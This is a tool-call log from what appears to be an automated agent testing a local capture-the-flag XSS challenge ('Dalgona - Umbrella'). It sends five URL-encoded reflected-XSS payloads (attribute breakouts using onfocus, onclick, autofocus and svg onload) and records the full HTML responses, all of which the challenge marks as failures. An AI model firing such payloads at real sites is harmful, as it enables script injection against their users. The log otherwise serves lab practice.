# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: xss_attr_escape_encoded_test
- **Call ID**: 3ETR8jEeRL1tyxhkczJ6KjNgbzw

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32830
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%20onfocus%3Dalert(%27XSS%27)%20autofocus%3D%22
    /page?name=%27%20onfocus%3D%27alert(%22XSS%22)%27%20autofocus%3D%27
    /page?name=x%22%20onclick%3D%22alert(%27XSS%27)
    /page?name=test%22%20type%3D%22text%22%20onfocus%3D%22alert(%27XSS%27)
    /page?name=%22%3E%3Csvg/onload%3Dalert(%27XSS%27)%3E
redirect-times: 0
regexp-match: (?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/5] /page?name=%22%3E%3Csvg/onload%3Dalert(%27XSS%27)%3E -> Status: 200, Size: 816 bytes
[info] [3/5] /page?name=x%22%20onclick%3D%22alert(%27XSS%27) -> Status: 200, Size: 1018 bytes
[info] [2/5] /page?name=%27%20onfocus%3D%27alert(%22XSS%22)%27%20autofocus%3D%27 -> Status: 200, Size: 1030 bytes
[info] [1/5] /page?name=%22%20onfocus%3Dalert(%27XSS%27)%20autofocus%3D%22 -> Status: 200, Size: 1028 bytes
[info] [4/5] /page?name=test%22%20type%3D%22text%22%20onfocus%3D%22alert(%27XSS%27) -> Status: 200, Size: 1033 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Request #5: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #5: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #3: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #3: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #3: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #3: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #3: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #3: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #3: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #2: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #2: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #2: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #2: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #2: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #2: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #2: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #4: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #4: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #4: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #4: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #4: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #4: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #4: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #1: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #1: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #1: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #1: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #1: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #1: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Request #1: Found regexp '(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1131071394.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=%22%3E%3Csvg/onload%3Dalert(%27XSS%27)%3E
Status: 200
Size: 816 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:06:55 GMT
Content-Length: 816


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class='solution-text'>Sorry, you can't use that tag </div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
   9 |         <head>
  10 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  11 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  12 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
                                                                            ^~~~          
  13 |             <title>Dalgona - Umbrella</title>
  14 |         </head>
  15 | 


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
   9 |         <head>
  10 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  11 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  12 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
                                                                                ^~~~      
  13 |             <title>Dalgona - Umbrella</title>
  14 |         </head>
  15 | 


--- Request #3 ---
Path: /page?name=x%22%20onclick%3D%22alert(%27XSS%27)
Status: 200
Size: 1018 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:06:57 GMT
Content-Length: 1018


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > x" onclick="alert('XSS')>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
   1 | HTTP/1.0 200 OK
   2 | Content-Type: text/html; charset=utf-8
   3 > X-XSS-Protection: 0
          ^~~~             
   4 | Server: Werkzeug/1.0.1 Python/2.7.18
   5 | Date: Sun, 31 May 2026 04:06:57 GMT
   6 | Content-Length: 1018


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  10 |         <head>
  11 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  12 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  13 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
                                                                            ^~~~          
  14 |             <title>Dalgona - Umbrella</title>
  15 |         </head>
  16 | 


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  10 |         <head>
  11 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  12 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  13 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
                                                                                ^~~~      
  14 |             <title>Dalgona - Umbrella</title>
  15 |         </head>
  16 | 


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  24 |                     <input type=text name=name placeholder="Enter your name..." > x" onclick="alert('XSS')>
  25 |                 </form>
  26 |             </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > x" onclick="alert('XSS')>
                                                                                             ^~~~~~~~~            
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > x" onclick="alert('XSS')>
                                                                                                      ^~~~~~~     
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > x" onclick="alert('XSS')>
                                                                                                             ^~~~ 
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #2 ---
Path: /page?name=%27%20onfocus%3D%27alert(%22XSS%22)%27%20autofocus%3D%27
Status: 200
Size: 1030 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:06:57 GMT
Content-Length: 1030


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > ' onfocus='alert("XSS")' autofocus='>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
   1 | HTTP/1.0 200 OK
   2 | Content-Type: text/html; charset=utf-8
   3 > X-XSS-Protection: 0
          ^~~~             
   4 | Server: Werkzeug/1.0.1 Python/2.7.18
   5 | Date: Sun, 31 May 2026 04:06:57 GMT
   6 | Content-Length: 1030


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  10 |         <head>
  11 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  12 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  13 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
                                                                            ^~~~          
  14 |             <title>Dalgona - Umbrella</title>
  15 |         </head>
  16 | 


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  10 |         <head>
  11 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  12 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  13 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
                                                                                ^~~~      
  14 |             <title>Dalgona - Umbrella</title>
  15 |         </head>
  16 | 


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  24 |                     <input type=text name=name placeholder="Enter your name..." > ' onfocus='alert("XSS")' autofocus='>
  25 |                 </form>
  26 |             </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > ' onfocus='alert("XSS")' autofocus='>
                                                                                            ^~~~~~~~~                         
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > ' onfocus='alert("XSS")' autofocus='>
                                                                                                     ^~~~~~~                  
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > ' onfocus='alert("XSS")' autofocus='>
                                                                                                            ^~~~              
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #4 ---
Path: /page?name=test%22%20type%3D%22text%22%20onfocus%3D%22alert(%27XSS%27)
Status: 200
Size: 1033 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:06:57 GMT
Content-Length: 1033


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > test" type="text" onfocus="alert('XSS')>
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
   1 | HTTP/1.0 200 OK
   2 | Content-Type: text/html; charset=utf-8
   3 > X-XSS-Protection: 0
          ^~~~             
   4 | Server: Werkzeug/1.0.1 Python/2.7.18
   5 | Date: Sun, 31 May 2026 04:06:57 GMT
   6 | Content-Length: 1033


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  10 |         <head>
  11 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  12 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  13 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
                                                                            ^~~~          
  14 |             <title>Dalgona - Umbrella</title>
  15 |         </head>
  16 | 


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  10 |         <head>
  11 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  12 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  13 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
                                                                                ^~~~      
  14 |             <title>Dalgona - Umbrella</title>
  15 |         </head>
  16 | 


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  24 |                     <input type=text name=name placeholder="Enter your name..." > test" type="text" onfocus="alert('XSS')>
  25 |                 </form>
  26 |             </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > test" type="text" onfocus="alert('XSS')>
                                                                                                            ^~~~~~~~~            
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > test" type="text" onfocus="alert('XSS')>
                                                                                                                     ^~~~~~~     
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > test" type="text" onfocus="alert('XSS')>
                                                                                                                            ^~~~ 
  25 |                 </form>
  26 |             </div>
  27 |         </div>


--- Request #1 ---
Path: /page?name=%22%20onfocus%3Dalert(%27XSS%27)%20autofocus%3D%22
Status: 200
Size: 1028 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 04:06:57 GMT
Content-Length: 1028


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > " onfocus=alert('XSS') autofocus=">
                </form>
            </div>
        </div>
    </html>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
   1 | HTTP/1.0 200 OK
   2 | Content-Type: text/html; charset=utf-8
   3 > X-XSS-Protection: 0
          ^~~~             
   4 | Server: Werkzeug/1.0.1 Python/2.7.18
   5 | Date: Sun, 31 May 2026 04:06:57 GMT
   6 | Content-Length: 1028


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  10 |         <head>
  11 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  12 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  13 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
                                                                            ^~~~          
  14 |             <title>Dalgona - Umbrella</title>
  15 |         </head>
  16 | 


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  10 |         <head>
  11 |             <link rel="shortcut icon" href="static/assets/fav-icon.png">
  12 |             <link rel="stylesheet" type="text/css" href="static/css/style.css">
  13 >             <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
                                                                                ^~~~      
  14 |             <title>Dalgona - Umbrella</title>
  15 |         </head>
  16 | 


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  24 |                     <input type=text name=name placeholder="Enter your name..." > " onfocus=alert('XSS') autofocus=">
  25 |                 </form>
  26 |             </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > " onfocus=alert('XSS') autofocus=">
                                                                                            ^~~~~~~~~                       
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > " onfocus=alert('XSS') autofocus=">
                                                                                                    ^~~~~~~                 
  25 |                 </form>
  26 |             </div>
  27 |         </div>


Regexp Match [(?i)(flag|success|correct|congratulations|on\w+=|alert\(|XSS)]:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." > " onfocus=alert('XSS') autofocus=">
                                                                                                           ^~~~             
  25 |                 </form>
  26 |             </div>
  27 |         </div>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=%22%3E%3Csvg/onload%3Dalert(%27XSS...   200      816       
[info] 3      /page?name=x%22%20onclick%3D%22alert(%27XSS%27)    200      1018      
[info] 2      /page?name=%27%20onfocus%3D%27alert(%22XSS%22...   200      1030      
[info] 4      /page?name=test%22%20type%3D%22text%22%20onfo...   200      1033      
[info] 1      /page?name=%22%20onfocus%3Dalert(%27XSS%27)%2...   200      1028      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
